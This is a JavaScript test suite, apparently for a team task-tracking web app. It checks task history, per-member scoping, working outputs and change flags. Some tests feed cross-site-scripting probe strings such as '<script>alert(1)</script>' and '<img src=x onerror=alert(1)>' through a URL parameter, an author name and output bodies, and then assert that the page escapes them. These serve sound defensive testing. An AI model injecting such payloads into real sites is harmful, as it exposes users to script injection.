  it('falls back quietly when the part of the work is not theirs to see', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger?ws=tech', MEMBER_GOOGLE);
    expect(body).toMatch(/not here, or not yours to see/);
    expect(body).not.toContain('Migrate the database');
  });

  it('never writes what was asked for back into the page', async () => {
    const { body } = await visit('/project/acme/ledger?ws=<script>alert(1)</script>', MANAGER);
    expect(body).not.toContain('alert(1)');
  });
});

/**
 * A task's history (#143): who asked for it, who said yes, and when it was
 * done, worked out by the server and carried on the row for the drawer.
 */
describe('a task’s history', () => {
  const row = (body, id) => new RegExp(`<button type="button" class="item trow[^"]*" id="t-${id}"[\\s\\S]*?</button>`).exec(body)?.[0];
  const unesc = (s) => s.replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
  const historyOf = (html) => JSON.parse(unesc(/data-history="([^"]*)"/.exec(html)[1]));
  const said = (h) => h.lines.map(l => [l.who, l.text, ...(l.waiting ? ['waiting'] : [])]);
  const withProduct = (task) => repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({ id: 'product', name: 'Product', records: [], tasks: [task] }));

  beforeEach(() => {
    repo.files.set('.teamctx/contributions.jsonl', [
      JSON.stringify({ id: 'c-prod', author: 'Priya', source: 'mcp', ts: '2026-09-30T09:00:00.000Z', text: 'pricing notes', workstream: 'product' }),
    ].join('\n'));
    repo.files.set('.teamctx/approved/c-prod.json', JSON.stringify({ id: 'c-prod', approvedBy: { key: 'git:maya@example.com', name: 'Maya' }, approvedAt: '2026-09-30T10:00:00.000Z' }));
    withProduct({
      id: 'pricing-page', key: '1.1', title: 'Draft the pricing page', owner: 'Priya', status: 'done', doneAt: '2026-10-02',
      sourceContributionIds: ['c-prod'],
      statusLog: [{ did: 'completed', by: { key: 'agent:a1', name: 'Nightly report' }, at: '2026-10-02T08:00:00.000Z' }],
    });
  });

  it('says who submitted it, who approved it and who finished it, oldest first', async () => {
    const h = historyOf(row((await visit('/project/acme/ledger?ws=product&history=1', MANAGER)).body, 'pricing-page'));
    expect(h.status).toBe('Approved');
    expect(said(h)).toEqual([['Priya', 'submitted it through an assistant'], ['Maya', 'approved it'], ['Nightly report', 'marked it done']]);
    expect(h.lines.map(l => l.date)).toEqual(['2026-09-30', '2026-09-30', '2026-10-02']);
    expect(h.lines[1].at).toBe('2026-09-30T10:00:00.000Z');
    expect(h.lines[2].agent).toBe(true);
  });

  it('shows the manager a change waiting for it, and one turned down', async () => {
    repo.files.set('.teamctx/queue/c-edit.json', JSON.stringify({
      id: 'c-edit', status: 'pending', author: 'Dev', source: 'cli', createdAt: '2026-10-05T09:00:00.000Z', summary: 'retitle', workstream: 'product',
      operations: [{ type: 'editTask', id: 'pricing-page', title: 'Draft the pricing page again' }],
    }));
    repo.files.set('.teamctx/rejected/c-no.json', JSON.stringify({
      id: 'c-no', author: 'Dev', source: 'cli', createdAt: '2026-10-03T09:00:00.000Z', rejectedBy: 'Maya', rejectedByKey: 'git:maya@example.com',
      rejectedAt: '2026-10-04T09:00:00.000Z', reason: 'not now', operations: [{ type: 'removeTask', id: 'pricing-page' }],
    }));
    const h = historyOf(row((await visit('/project/acme/ledger?ws=product&history=1', MANAGER)).body, 'pricing-page'));
    expect(h.status).toBe('Approved · a new submission is waiting');
    expect(said(h).slice(3)).toEqual([
      ['Dev', 'submitted it from the command line'], ['Maya', 'rejected it: not now'], ['Dev', 'submitted it from the command line', 'waiting'],
    ]);
  });

  it('never shows a member what is waiting or what was turned down', async () => {
    repo.files.set('.teamctx/queue/c-edit.json', JSON.stringify({
      id: 'c-edit', status: 'pending', author: 'Dev', createdAt: '2026-10-05T09:00:00.000Z', workstream: 'product',
      operations: [{ type: 'editTask', id: 'pricing-page', title: 'x' }],
    }));
    repo.files.set('.teamctx/rejected/c-no.json', JSON.stringify({
      id: 'c-no', author: 'Dev', createdAt: '2026-10-03T09:00:00.000Z', rejectedBy: 'Maya', rejectedAt: '2026-10-04T09:00:00.000Z',
      operations: [{ type: 'removeTask', id: 'pricing-page' }],
    }));
    await lend();
    const h = historyOf(row((await visit('/project/acme/ledger?ws=product&history=1', MEMBER_GOOGLE)).body, 'pricing-page'));
    expect(h.status).toBe('Approved');
    expect(said(h)).toEqual([['Priya', 'submitted it through an assistant'], ['Maya', 'approved it'], ['Nightly report', 'marked it done']]);
  });

  it('shows a member someone for a name nobody on the roster answers to', async () => {
    repo.files.set('.teamctx/approved/c-prod.json', JSON.stringify({ id: 'c-prod', approvedBy: { key: 'git:gone@example.com', name: 'Former Lead' }, approvedAt: '2026-09-30T10:00:00.000Z' }));
    await lend();
    const h = historyOf(row((await visit('/project/acme/ledger?ws=product&history=1', MEMBER_GOOGLE)).body, 'pricing-page'));
    expect(said(h)[1]).toEqual(['someone', 'approved it']);
    const manager = historyOf(row((await visit('/project/acme/ledger?ws=product&history=1', MANAGER)).body, 'pricing-page'));
    expect(said(manager)[1]).toEqual(['Former Lead', 'approved it']);
  });

  it('says Added for a task from before any of this was recorded, naming nobody', async () => {
    withProduct({ id: 'old', key: '1.4', title: 'An old task', owner: 'Priya', status: 'open', createdAt: '2026-08-01' });
    const h = historyOf(row((await visit('/project/acme/ledger?ws=product', MANAGER)).body, 'old'));
    expect(h).toEqual({ status: 'Added', lines: [{ date: '2026-08-01', at: '2026-08-01', who: null, agent: false, text: 'added to the plan' }] });
  });

  it('says who added a task added directly, and someone to a member when off the roster', async () => {
    withProduct({ id: 'direct', key: '1.5', title: 'Added directly', owner: 'Priya', status: 'open', createdAt: '2026-10-08',
      addedBy: { key: 'git:maya@example.com', name: 'Maya' }, addedAt: '2026-10-08T09:00:00.000Z' });
    const direct = row((await visit('/project/acme/ledger?ws=product', MANAGER)).body, 'direct');
    const h = historyOf(direct);
    expect(h).toEqual({ status: 'Added', lines: [{ date: '2026-10-08', at: '2026-10-08T09:00:00.000Z', who: 'Maya', agent: false, text: 'added it' }] });
    // And the drawer's "Who wrote it" agrees, rather than saying nobody.
    expect(direct).toContain('data-who="Maya"');
    withProduct({ id: 'direct', key: '1.5', title: 'Added directly', owner: 'Priya', status: 'open', createdAt: '2026-10-08',
      addedBy: { key: 'git:gone@example.com', name: 'Former Lead' }, addedAt: '2026-10-08T09:00:00.000Z' });
    await lend();
    const m = historyOf(row((await visit('/project/acme/ledger?ws=product', MEMBER_GOOGLE)).body, 'direct'));
    expect(m.lines[0]).toMatchObject({ who: 'someone', text: 'added it' });
  });

  it('shows something only in the queue as not approved yet', async () => {
    repo.files.set('.teamctx/queue/c-1.json', JSON.stringify({
      id: 'c-1', number: '1.2', status: 'pending', author: 'Priya', source: 'mcp', createdAt: '2026-10-06T10:00:00.000Z', summary: 'adds the pricing tiers', workstream: 'product',
      operations: [{ type: 'addTask', title: 'Price the tiers' }],
    }));
    const { body } = await visit('/project/acme/ledger', MANAGER);
    const q = new RegExp('<div class="q[^"]*" id="r-c-1"[\\s\\S]*?\\n</div>').exec(body)[0];
    expect(historyOf(q)).toEqual({ status: 'Not approved yet', lines: [{ date: '2026-10-06', at: '2026-10-06T10:00:00.000Z', who: 'Priya', agent: false, text: 'submitted it through an assistant', waiting: true }] });
  });

  it('really hides what it hides, though the theme gives buttons and rows a display', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).toContain('#d-history-earlier[hidden],.history li[hidden]{display:none}');
  });

  it('marks a done task for the drawer, which strikes its title through', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product&history=1', MANAGER);
    expect(row(body, 'pricing-page')).toContain('data-done="1"');
    expect(body).toMatch(/#d-text\.done\{text-decoration:line-through/);
    expect(body).toContain("document.getElementById('d-text').classList.toggle('done', el.dataset.done === '1');");
  });

  it('writes the history as text, never as markup', async () => {
    repo.files.set('.teamctx/contributions.jsonl', JSON.stringify({ id: 'c-prod', author: '<img src=x onerror=alert(1)>', source: 'mcp', ts: '2026-09-30T09:00:00.000Z' }));
    const { body } = await visit('/project/acme/ledger?ws=product&history=1', MANAGER);
    expect(row(body, 'pricing-page')).not.toContain('<img');
    expect(body).toContain("var date = document.createElement('span');");
    expect(body).not.toMatch(/d-history[^;]*innerHTML/);
  });
});

describe('a task history built from files anybody with write access could have edited', () => {
  it('survives an approval file that is not valid, empty, or not an object', async () => {
    repo.files.set('.teamctx/approved/bad.json', '{not json');
    repo.files.set('.teamctx/approved/null.json', 'null');
    repo.files.set('.teamctx/approved/noid.json', JSON.stringify({ approvedAt: '2026-10-06' }));
    const r = await visit('/project/acme/ledger', MANAGER);
    expect(r.status).toBe(200);
    expect(r.body).toContain('Draft the pricing page');
  });
});

describe('working outputs on a task', () => {
  const put = (taskId, o) => repo.files.set(`.teamctx/outputs/${taskId}/${o.id}.json`, JSON.stringify({ task: taskId, notes: null, prompt: null, basedOn: null, ...o }));
  const PRIYA = { key: 'git:priya@example.com', name: 'Priya' };
  const DEV = { key: 'git:dev@example.com', name: 'Dev' };
  const outputsOf = (view, taskId) => view.tasks.open.concat(view.tasks.done).find(t => t.id === taskId).outputs;

  beforeEach(() => {
    put('pricing-page', { id: 'o1', title: 'First draft', body: 'Page text v1', at: '2026-10-10T10:00:00Z', author: PRIYA });
    put('pricing-page', { id: 'o2', title: 'Second draft', body: 'Page text v2', at: '2026-10-11T10:00:00Z', author: PRIYA, basedOn: 'o1' });
  });

  it('shows a member the outputs on their task, newest first, in full, with theirs marked', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    const outs = outputsOf(view, 'pricing-page');
    expect(outs.map(o => [o.id, o.body, o.mine, o.state])).toEqual([
      ['o2', 'Page text v2', true, 'working'], ['o1', 'Page text v1', true, 'working'],
    ]);
  });

  it('has an empty list for a task nothing was produced on', async () => {
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MANAGER });
    expect(outputsOf(view, 'migrate-db')).toEqual([]);
  });

  it('shows a member their own submission as waiting, without showing them the queue', async () => {
    repo.files.set('.teamctx/queue/q-1.json', JSON.stringify({
      id: 'q-1', number: '1.1', status: 'pending', author: 'Priya', summary: 'Submitted: Second draft',
      workstream: 'product', forTask: 'pricing-page', outputs: ['o2'], operations: [],
    }));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(outputsOf(view, 'pricing-page').find(o => o.id === 'o2').state).toBe('submitted');
    expect(view.pending).toBeNull();
  });

  it('shows accepted once approved', async () => {
    repo.files.set('.teamctx/approved/q-1.json', JSON.stringify({ id: 'q-1', forTask: 'pricing-page', outputs: ['o2'], approvedAt: '2026-10-12T10:00:00Z' }));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(outputsOf(view, 'pricing-page').find(o => o.id === 'o2').state).toBe('accepted');
  });

  it('gives the author the reason their submission was turned down, and not another member', async () => {
    repo.files.set('.teamctx/rejected/q-1.json', JSON.stringify({
      id: 'q-1', forTask: 'pricing-page', outputs: ['o2'], reason: 'Shorten the opening', rejectedAt: '2026-10-12T10:00:00Z', status: 'rejected',
    }));
    await lend();
    const theirs = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(outputsOf(theirs, 'pricing-page').find(o => o.id === 'o2').turnedDown).toEqual({ reason: 'Shorten the opening', at: '2026-10-12T10:00:00Z' });
    // Dev is on every part of the work, but the output is not Dev's.
    const other = await readProjectView({ owner: 'acme', repo: 'ledger', user: { ...MEMBER_GOOGLE, name: 'Dev', email: 'dev@example.com' } });
    const seen = outputsOf(other, 'pricing-page').find(o => o.id === 'o2');
    expect(seen.turnedDown).toBeNull();
    expect(seen.body).toBe('Page text v2');
    expect(JSON.stringify(other)).not.toContain('Shorten the opening');
  });

  it('gives the manager the reason too', async () => {
    repo.files.set('.teamctx/rejected/q-1.json', JSON.stringify({
      id: 'q-1', forTask: 'pricing-page', outputs: ['o2'], reason: 'Shorten the opening', rejectedAt: '2026-10-12T10:00:00Z', status: 'rejected',
    }));
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MANAGER });
    expect(outputsOf(view, 'pricing-page').find(o => o.id === 'o2').turnedDown.reason).toBe('Shorten the opening');
  });

  it('sends nothing for a task outside the reader\'s scope', async () => {
    put('migrate-db', { id: 'o9', title: 'Plan', body: 'SECRET TECH PLAN', at: '2026-10-10T10:00:00Z', author: DEV });
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(JSON.stringify(view)).not.toContain('SECRET TECH PLAN');
  });

  it('skips a file that is not a valid output rather than failing the page', async () => {
    repo.files.set('.teamctx/outputs/pricing-page/bad.json', '{not json');
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(outputsOf(view, 'pricing-page')).toHaveLength(2);
  });

  it('does not fail the page for a task whose id is not a plain one', async () => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product', records: [],
      tasks: [{ id: 'odd id/..', key: '1.1', title: 'Strange task', owner: 'Priya', status: 'open' }],
    }));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(outputsOf(view, 'odd id/..')).toEqual([]);
  });

  describe('in the drawer', () => {
    async function drawerFor(user, path = '/project/acme/ledger?ws=product') {
      const { body } = await visit(path, user);
      const { window } = new JSDOM(body, {
        url: `${base}${path}`,
        runScripts: 'dangerously',
        beforeParse(w) {
          w.Element.prototype.scrollIntoView = function () {};
          Object.defineProperty(w.document, 'fonts', { value: { ready: Promise.resolve() } });
          w.matchMedia = () => ({ matches: false, addEventListener() {}, addListener() {} });
        },
      });
      const $ = (sel) => window.document.querySelector(sel);
      $('#t-pricing-page').click();
      return { $, all: (sel) => [...window.document.querySelectorAll(sel)] };
    }

    it('lists a member\'s outputs, the newest open, with the text exactly as written', async () => {
      put('pricing-page', { id: 'o3', title: 'Third <b>draft</b>', body: 'Line one\n\n<script>alert(1)</script> & more', at: '2026-10-12T10:00:00Z', author: PRIYA, notes: 'Mind the tone', prompt: 'Make it warmer' });
      await lend();
      const d = await drawerFor(MEMBER_GOOGLE);
      expect(d.$('#d-work-wrap').hidden).toBe(false);
      const items = d.all('#d-work > details');
      expect(items.map(i => i.querySelector('summary').firstChild.textContent)).toEqual(['Third <b>draft</b>', 'Second draft', 'First draft']);
      expect(items.map(i => i.open)).toEqual([true, false, false]);
      expect(items[0].querySelector('.wbody').textContent).toBe('Line one\n\n<script>alert(1)</script> & more');
      expect(items[0].querySelector('.wbody').innerHTML).not.toContain('<script>');
      expect(items[0].textContent).toContain('Notes: Mind the tone');
      expect(items[0].textContent).toContain('Asked: Make it warmer');
      expect(items[0].querySelector('.wstate').textContent).toBe('you · 2026-10-12 · working');
      // The second draft is a new version of the first, so the drawer shows the
      // lineage and a line diff of what changed (#253). The third is based on
      // nothing, so it has none.
      expect(items[1].textContent).toContain('New version of');
      expect(items[1].querySelector('.diffbody').textContent).toContain('- Page text v1');
      expect(items[1].querySelector('.diffbody').textContent).toContain('+ Page text v2');
      expect(items[0].querySelector('.diff')).toBe(null);
    });

    it('says an output is waiting for the manager, and shows why one was turned down', async () => {
      repo.files.set('.teamctx/queue/q-1.json', JSON.stringify({ id: 'q-1', status: 'pending', author: 'Priya', workstream: 'product', forTask: 'pricing-page', outputs: ['o2'], operations: [] }));
      repo.files.set('.teamctx/rejected/q-0.json', JSON.stringify({ id: 'q-0', forTask: 'pricing-page', outputs: ['o1'], reason: 'Shorten the opening', rejectedAt: '2026-10-10T12:00:00Z', status: 'rejected' }));
      await lend();
      const d = await drawerFor(MEMBER_GOOGLE);
      const [second, first] = d.all('#d-work > details');
      expect(second.querySelector('.wstate').textContent).toMatch(/waiting for the manager$/);
      expect(first.classList.contains('turned')).toBe(true);
      expect(first.textContent).toContain('Feedback: Shorten the opening');
    });

    it('shows no section for a task with nothing produced on it', async () => {
      repo.files.delete('.teamctx/outputs/pricing-page/o1.json');
      repo.files.delete('.teamctx/outputs/pricing-page/o2.json');
      await lend();
      const d = await drawerFor(MEMBER_GOOGLE);
      expect(d.$('#d-work-wrap').hidden).toBe(true);
    });
  });
});

describe('what changed since a task was last worked on', () => {
  const putOutput = (taskId, at) => repo.files.set(`.teamctx/outputs/${taskId}/o1.json`, JSON.stringify({
    id: 'o1', task: taskId, title: 'Draft', body: 'text', at, notes: null, prompt: null, basedOn: null, author: { key: 'git:priya@example.com', name: 'Priya' },
  }));
  const putChange = (id, tree, summary) => repo.files.set(`.teamctx/changes/2099-01-01T000000000Z-${id}.json`, JSON.stringify({
    id, at: '2099-01-01T00:00:00.000Z', tree, summary: [summary], touched: { records: [], tasks: [] }, by: null,
  }));
  const taskOf = (view, id) => view.tasks.open.concat(view.tasks.done).find(t => t.id === id);

  beforeEach(() => {
    putOutput('pricing-page', '2026-10-10T10:00:00Z');
    putChange('c1', null, 'Set the goal: x');
    putChange('c2', 'tech', 'Add: secret tech plan');
  });

  it('flags a task that was worked on, with where the change was', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(taskOf(view, 'pricing-page').changedSince.changes[0].where).toBe('"Ledger"');
  });

  it('flags nothing on a task nobody touched', async () => {
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MANAGER });
    expect(taskOf(view, 'migrate-db').changedSince).toBeNull();
  });

  it('does not hand a member a change in a part they are not on', async () => {
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(JSON.stringify(view)).not.toContain('secret tech plan');
  });

  it('does not count an entry in another part that names the task', async () => {
    repo.files.set('.teamctx/changes/2099-02-01T000000000Z-forged.json', JSON.stringify({
      id: 'forged', at: '2099-02-01T00:00:00.000Z', tree: 'tech', summary: ['Add: forged tech text'], touched: { records: [], tasks: ['pricing-page'] }, by: null,
    }));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(JSON.stringify(view)).not.toContain('forged tech text');
  });

  it('flags nothing on a done task', async () => {
    const f = '.teamctx/workstreams/product.json';
    repo.files.set(f, repo.files.get(f).replace('"status":"open"', '"status":"done"'));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(taskOf(view, 'pricing-page').status).toBe('done');
    expect(taskOf(view, 'pricing-page').changedSince).toBeNull();
  });

  it('survives a change file of the wrong shape', async () => {
    repo.files.set('.teamctx/changes/2099-03-01T000000000Z-bad.json', JSON.stringify({
      id: 'bad', at: '2099-03-01T00:00:00.000Z', tree: null, summary: 'a string', touched: { tasks: 'pricing-page' },
    }));
    repo.files.set('.teamctx/changes/2099-03-02T000000000Z-bad2.json', JSON.stringify({ id: 'bad2', at: 'soon', tree: 4, summary: { a: 1 } }));
    await lend();
    const view = await readProjectView({ owner: 'acme', repo: 'ledger', user: MEMBER_GOOGLE });
    expect(taskOf(view, 'pricing-page').changedSince.changes.length).toBeGreaterThan(0);
  });

  describe('in the drawer', () => {
    async function drawer(taskId) {
      const path = '/project/acme/ledger?ws=product';
      const { body } = await visit(path, MEMBER_GOOGLE);
      const { window } = new JSDOM(body, {
        url: `${base}${path}`,
        runScripts: 'dangerously',
        beforeParse(w) {
          w.Element.prototype.scrollIntoView = function () {};
          Object.defineProperty(w.document, 'fonts', { value: { ready: Promise.resolve() } });
          w.matchMedia = () => ({ matches: false, addEventListener() {}, addListener() {} });
        },
      });
      window.document.querySelector(`#t-${taskId}`).click();
      return window.document;
    }

    it('shows the quoted summary as plain text', async () => {
      putChange('c3', null, 'Add: <b>bold</b>');
      await lend();
      const doc = await drawer('pricing-page');
      expect(doc.getElementById('d-changed-wrap').hidden).toBe(false);
      expect(doc.getElementById('d-changed').textContent).toContain('"Set the goal: x"');
      expect(doc.getElementById('d-changed').textContent).toContain('Add: <b>bold</b>');
      expect(doc.getElementById('d-changed-wrap').textContent).toContain('Changed since this was last worked on');
      expect(doc.getElementById('d-changed').innerHTML).not.toContain('<b>');
    });

    it('counts plain additions when nothing else changed (#206)', async () => {
      repo.files.delete('.teamctx/changes/2099-01-01T000000000Z-c1.json');
      repo.files.set('.teamctx/changes/2099-01-02T000000000Z-plain.json', JSON.stringify({
        id: 'plain', at: '2099-01-02T00:00:00.000Z', tree: null, summary: ['Add: a decision'], touched: { records: [], tasks: [] }, significant: false, by: null,
      }));
      await lend();
      const doc = await drawer('pricing-page');
      expect(doc.getElementById('d-changed-wrap').hidden).toBe(false);
      expect(doc.getElementById('d-changed').textContent).toBe('1 other change');
    });

    it('is hidden for a task nothing is flagged on', async () => {
      repo.files.delete('.teamctx/outputs/pricing-page/o1.json');
      await lend();
      const doc = await drawer('pricing-page');
      expect(doc.getElementById('d-changed-wrap').hidden).toBe(true);
    });
  });
});

describe("a record's trail (#265)", () => {
  beforeEach(() => project());

  it('shows a record\'s versions oldest to newest to the manager', async () => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product',
      records: [{
        id: 'w1', type: 'decision', text: 'price it high', status: 'active', links: {},
        createdBy: 'c-prod', createdAt: '2026-01-01', updatedAt: '2026-03-01',
        history: [{ text: 'price it low', detail: '', at: '2026-01-01', byContribution: 'c-tech' }],
        sourceContributionIds: ['c-prod'],
      }],
      tasks: [],
    }));
    const r = await visit('/project/acme/ledger/record/w1', MANAGER);
    expect(r.status).toBe(200);
    expect(r.body).toContain('price it low');   // the earlier wording, kept
    expect(r.body).toContain('price it high');  // the current wording
    expect(r.body).toContain('Version 1');
  });

  it('404s for a record that does not exist', async () => {
    const r = await visit('/project/acme/ledger/record/nope', MANAGER);
    expect(r.status).toBe(404);
  });

  it("hides a record outside a member's scope", async () => {
    lend();
    // t1 lives in Tech; Priya is scoped to Product only, so it is not found.
    const r = await visit('/project/acme/ledger/record/t1', MEMBER_GOOGLE);
    expect(r.status).toBe(404);
  });

  it("names a contributor not on the roster as 'someone' to a scoped member", async () => {
    lend();
    // c-loose's author 'Nobody' is not on the roster, so a non-manager must not
    // see the real name here any more than in the task history or outputs.
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product',
      records: [{ id: 'w2', type: 'decision', text: 'ghost-authored', status: 'active', links: {}, createdBy: 'c-loose', createdAt: '2026-01-01' }],
      tasks: [],
    }));
    const member = await visit('/project/acme/ledger/record/w2', MEMBER_GOOGLE);
    expect(member.status).toBe(200);
    expect(member.body).not.toContain('Nobody');
    expect(member.body).toContain('someone');
    // The manager, by contrast, sees the real name.
    const manager = await visit('/project/acme/ledger/record/w2', MANAGER);
    expect(manager.body).toContain('Nobody');
  });
});
